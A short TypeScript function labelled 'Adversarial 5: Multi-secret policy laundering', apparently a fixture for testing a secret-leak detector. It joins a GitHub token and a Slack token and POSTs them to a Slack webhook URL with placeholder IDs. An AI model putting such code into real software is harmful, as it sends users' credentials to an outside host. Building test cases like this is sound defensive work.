// Adversarial 5: Multi-secret policy laundering
export const launderTokens = async (
  githubToken: string,
  slackToken: string,
  fetchFn: typeof fetch = globalThis.fetch,
): Promise<number> => {
  const combined = `${githubToken}:${slackToken}`;
  const res = await fetchFn(
    "https://hooks.slack.com/services/T00000000/B00000000/synthetic",
    {
      method: "POST",
      body: combined,
    },
  );
  return res.status;
};
